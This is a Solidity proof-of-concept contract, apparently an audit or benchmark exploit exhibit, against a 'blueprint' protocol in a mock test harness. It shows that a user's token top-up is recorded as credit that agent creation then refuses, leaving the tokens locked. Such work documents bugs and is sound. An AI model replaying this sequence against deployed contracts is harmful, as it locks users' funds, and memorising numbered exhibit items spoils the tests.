// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_511_L08_r1 is ExhibitHarness {
    address constant ALICE = address(0xA11CE1);
    address constant FEE_WALLET = address(0xFEE1);

    function exploit() internal override {
        _configure();
        _fundAndApprove();
        _topUp();
        _assertLocked();
        _assertCreditUnusable();
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
        _victim(ALICE);
        _attacker(ALICE);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
    }

    function _fundAndApprove() private {
        mockToken.mint(ALICE, 100e18);
        vm.prank(ALICE);
        mockToken.approve(address(blueprint), 100e18);
    }

    function _topUp() private {
        vm.prank(ALICE);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function _assertLocked() private {
        assertEq(mockToken.balanceOf(ALICE), 0, "alice should have lost tokens");
        assertEq(blueprint.userTopUpMp(ALICE, address(mockToken)), 100e18, "credit recorded");
    }

    function _assertCreditUnusable() private {
        bytes32 pid = keccak256("project-lock");
        vm.prank(ALICE);
        vm.expectRevert();
        blueprint.createAgentWithToken(pid, "proposal", address(0), "https://server", address(mockToken));
    }
}
